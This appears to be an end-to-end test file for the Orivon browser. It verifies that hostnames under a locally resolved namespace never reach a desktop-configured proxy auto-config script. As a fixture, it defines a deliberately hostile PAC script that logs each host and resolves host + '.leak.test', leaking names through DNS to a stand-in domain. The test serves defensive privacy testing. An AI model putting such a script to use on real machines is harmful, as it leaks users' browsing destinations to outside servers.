// A computer whose desktop names a proxy script, and a namespace a resolver installed while the browser runs serves (here `.fixturens`).
// The script is Orivon's to copy, wrapped so that every host on the integration path is answered the name front before the script's own
// text runs; the router decides which hosts those are, so a name under the live namespace is never put to the script, however it is spelled
// (with the root dot, with an empty label after the suffix) and whoever asks (a tab, a page's picture, fetch, WebSocket and hint to connect
// ahead, the shell's own request). The script here says each host it is run with (`alert`, which Chromium's net log records) and resolves it
// (`dnsResolve`), so a name put to it would show in the log and be handed to a DNS server. The control is an ordinary site, which the script
// does see.
//
//   node scripts/build/build-e2e.mjs && node scripts/run/run-headless.mjs npx vitest run --config test/vitest.e2e.config.ts test/web3/e2e-live-namespace-script-copy.test.ts
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { startFixtureGateway } from '../apps/ipfs-gateway/gateway.mjs'
import { fixturensResolverFiles } from '../apps/integrations/fixturens-resolver/site.mjs'
import { assertNoElectronSurvivors, mainOutput } from '../support/launch-electron.mjs'
import { closeElectronApp } from '../support/e2e-helpers.js'
import { stubNativeDialogs } from '../support/question-support.js'
import { findChrome, waitFor } from '../support/smoke-helpers.mjs'
import { installResolver } from '../integrations/resolver-install-support.js'
import { launchPhase, ownedByPublisher, startRig } from './app-update-support.js'
import type { Rig } from './app-update-support.js'
import { withDeclaredTree } from './first-visit-support.js'
import { exactly, gnomeScriptProxy, launchWithoutDesktop, nameFrontAnswer, ORDINARY, recordLoadFailures, report, reportedMirror, resolved, startLoggingProxy, startScriptServer, visitReporting, waitForAnswer } from './system-proxy-support.js'
import type { LoggingProxy, Running, ScriptServer } from './system-proxy-support.js'
import { ALL_BUT_ROOT_DOT_RESOLVER, readNetLog, readPacAlerts, startNetLog, stopNetLog } from './root-dot-support.js'
import type { NetLogFacts } from './root-dot-support.js'

const LINUX = process.platform === 'linux'
const SETUP_TIMEOUT_MS = 300_000
/** The namespace the fixture resolver is installed for. */
const LIVE = 'fixturens'
const RESOLVER_SITE = 'fixturens-resolver.eth'
const CONTROL_TITLE = 'live script copy fixture'
const CONTROL_PAGE = { 'index.html': `<!doctype html><meta charset="utf-8"><title>${CONTROL_TITLE}</title><body>served by the resolver</body>` }
/** Every root-dot name this run asks for starts with this, so the net log is searched for a word. */
const ROOTED = 'copyroot-'
const HINTS = 'http://hints.test:8080/'
/** What a front's refusal of a tunnel comes to in Chromium. */
const REFUSED_TUNNEL = 'ERR_TUNNEL_CONNECTION_FAILED'

/** Says which host it is run with, resolves it, and sends it to the proxy that serves the ordinary sites: the same answer to every question, so the copy agrees with Chromium's own session. */
const hostileScript = (port: number): string =>
  `function FindProxyForURL(url, host) { alert("asked " + host); dnsResolve(host + ".leak.test"); return "PROXY 127.0.0.1:${String(port)}" }`

/** A page that asks for names under the live namespace in every way a page can: a hint to connect ahead, a picture, a script's `fetch` and WebSocket, each with and without the root dot, and with an empty label after the suffix. It retitles itself once its requests have ended. */
const HINTS_BODY = `<link rel="preconnect" href="https://${ROOTED}pre.${LIVE}.">
<link rel="preconnect" href="https://pre.${LIVE}"><img src="https://img.${LIVE}/a.png"><img src="https://${ROOTED}img.${LIVE}./a.png">
<script>
const socketEnds = (address) => new Promise((done) => { const socket = new WebSocket(address); socket.onclose = socket.onerror = () => { done() } })
Promise.allSettled([fetch('https://fetched.${LIVE}/a'), fetch('https://${ROOTED}fetched.${LIVE}./a'), fetch('https://${ROOTED}tailfetched.${LIVE}..x./a'), socketEnds('wss://sock.${LIVE}/'), socketEnds('wss://${ROOTED}sock.${LIVE}../'), socketEnds('wss://${ROOTED}tailsock.${LIVE}..x./')])
  .then(() => { document.title = 'live hints settled' })
</script>`

let scratch = ''
let rig: Rig

beforeAll(async () => {
  scratch = mkdtempSync(join(tmpdir(), 'orivon-live-script-copy-'))
  const probe = await startFixtureGateway({ page: CONTROL_PAGE }, {})
  const cid = probe.roots['page']!
  await probe.close()
  const resolver = await withDeclaredTree(fixturensResolverFiles({ names: Object.fromEntries(['control', 'img', 'fetched', 'sock', 'pre'].map((label) => [`${label}.${LIVE}`, { ownerDefault: { type: 'ipfs', value: `ipfs://${cid}` } }])) }))
  rig = await startRig({ resolver, page: CONTROL_PAGE, site: { 'index.html': '<!doctype html><meta charset="utf-8"><title>verified fixture</title><body>verified</body>' } }, {})
})

afterAll(async () => {
  await rig.close()
  rmSync(scratch, { recursive: true, force: true })
  expect(await assertNoElectronSurvivors()).toEqual([])
})

describe.skipIf(!LINUX)('a computer whose desktop names a proxy script, and a namespace a resolver installed while the browser runs serves', () => {
  let proxy: LoggingProxy
  let scripts: ScriptServer
  let running: Running
  let reported: Awaited<ReturnType<typeof reportedMirror>>
  let facts: {
    ordinary: Awaited<ReturnType<typeof visitReporting>>
    hints: Awaited<ReturnType<typeof visitReporting>>
    control: Awaited<ReturnType<typeof visitReporting>>
    eth: Awaited<ReturnType<typeof visitReporting>>
    rooted: Array<Awaited<ReturnType<typeof visitReporting>>>
    live: Record<string, string>
    liveRooted: Record<string, string>
    ordinarySessions: Record<string, string>
    fromMain: string
    alerts: string[]
    rootedLog: NetLogFacts
    ordinaryLog: NetLogFacts
    front: string
  }

  beforeAll(async () => {
    proxy = await startLoggingProxy()
    proxy.serve('ordinary.test:8080', 'ordinary via the proxy')
    proxy.serve('hints.test:8080', 'live hints', HINTS_BODY)
    scripts = await startScriptServer()
    scripts.serve(hostileScript(proxy.port))
    const launched = await launchWithoutDesktop(async () => await launchPhase(rig, { names: { 'fixture.eth': 'site', [RESOLVER_SITE]: 'resolver' }, owners: ownedByPublisher(RESOLVER_SITE), args: [ALL_BUT_ROOT_DOT_RESOLVER], env: gnomeScriptProxy(mkdtempSync(join(scratch, 'desktop-')), scripts.url).env }))
    running = { app: launched, chrome: findChrome(launched) }
    const { app, chrome } = running
    await recordLoadFailures(app)
    await stubNativeDialogs(app)
    const copied = await waitFor(() => mainOutput(app).includes('system proxy: copied (gnome, script, copied)'), 90_000)
    if (!copied) throw new Error('the mirror never copied the script')
    if ((await installResolver(app)) !== 'installed') throw new Error('the resolver was not installed')
    const front = await nameFrontAnswer(app)
    await waitForAnswer(app, `https://control.${LIVE}/`, exactly(front), 45_000)
    const logPath = join(scratch, 'net.json')
    await startNetLog(app, logPath)
    const ordinary = await visitReporting(app, chrome, ORDINARY, 'ordinary via the proxy')
    const control = await visitReporting(app, chrome, `https://control.${LIVE}/`, CONTROL_TITLE)
    const eth = await visitReporting(app, chrome, 'https://fixture.eth/', 'verified fixture')
    const rooted = []
    for (const url of [`https://${ROOTED}main.${LIVE}./`, `https://${ROOTED}twice.${LIVE}../`, `https://${ROOTED}tail.${LIVE}..x./`]) rooted.push(await visitReporting(app, chrome, url, 'never shown'))
    const hints = await visitReporting(app, chrome, HINTS, 'live hints settled', 40_000)
    const fromMain = await app.evaluate(async ({ net }, target) => { try { const response = await net.fetch(target); return `status ${String(response.status)}` } catch (error) { return String(error) } }, `https://${ROOTED}own.${LIVE}./`)
    await new Promise((resolve) => { setTimeout(resolve, 1_500) })
    await stopNetLog(app)
    facts = {
      ordinary,
      hints,
      control,
      eth,
      rooted,
      live: await resolved(app, `https://own.${LIVE}/`),
      liveRooted: await resolved(app, `https://${ROOTED}own.${LIVE}./`),
      ordinarySessions: await resolved(app, 'https://ordinary.test/'),
      fromMain,
      alerts: await readPacAlerts(logPath),
      rootedLog: await readNetLog(logPath, ROOTED),
      ordinaryLog: await readNetLog(logPath, 'ordinary.test'),
      front
    }
    reported = await reportedMirror(app, chrome)
    report('live namespace under a script copy', { ...facts, mirror: reported.fact, proxySaw: proxy.seen.filter((line) => !line.includes('gvt1.com')) })
  }, SETUP_TIMEOUT_MS)

  afterAll(async () => {
    await closeElectronApp(running.app)
    await proxy.close()
    await scripts.close()
  }, 60_000)

  it('has copied the script, which the report says', () => {
    expect(reported.fact).toEqual({ source: 'gnome', mode: 'script', state: 'mirrored', reason: 'copied' })
  })

  it('still runs the script for an ordinary site, so the net log would show a name put to it', () => {
    expect(facts.ordinary.result, JSON.stringify(facts.ordinary)).toBe('page')
    expect(facts.hints.result, JSON.stringify(facts.hints)).toBe('page')
    expect(facts.alerts.join('\n')).toContain('asked ordinary.test')
    expect(facts.alerts.join('\n')).toContain('asked hints.test')
    expect(Object.values(facts.ordinarySessions)).toEqual(Object.values(facts.ordinarySessions).map(() => `PROXY 127.0.0.1:${String(proxy.port)}`))
    expect(facts.ordinaryLog.proxies.join('\n'), 'the net log reading finds the proxy list a request resolved to').toContain(`PROXY 127.0.0.1:${String(proxy.port)}`)
  })

  it('answers the name front for a name under the live namespace in every session kind, with and without the root dot', () => {
    for (const kind of Object.keys(facts.live)) {
      expect(facts.live[kind], `${kind} session`).toBe(facts.front)
      expect(facts.liveRooted[kind], `${kind} session, with the root dot`).toBe(facts.front)
    }
  })

  it('opens the live namespace\'s names through the name front and never puts one to the script or the proxy: no tab, picture, fetch, socket, hint or request of the shell\'s own', () => {
    expect(facts.control.result, JSON.stringify(facts.control)).toBe('page')
    expect(facts.eth.result, JSON.stringify(facts.eth)).toBe('page')
    for (const visit of facts.rooted) expect(visit, JSON.stringify(visit)).toMatchObject({ result: 'error', error: REFUSED_TUNNEL })
    expect(facts.fromMain).not.toBe('status 200')
    expect(facts.rootedLog.requests, 'the net log saw the requests for the root-dot names').toBeGreaterThan(0)
    expect(facts.alerts.filter((said) => said.includes(LIVE) || said.includes('fixture.eth'))).toEqual([])
    expect(proxy.seen.filter((line) => line.includes(LIVE) || line.includes('fixture.eth'))).toEqual([])
    expect(facts.rootedLog.lookups, 'host-resolution events for a root-dot name').toEqual([])
    expect(facts.rootedLog.proxies.filter((list) => list.includes(`127.0.0.1:${String(proxy.port)}`)), 'a proxy list that names the script\'s proxy for a root-dot name').toEqual([])
  })
})
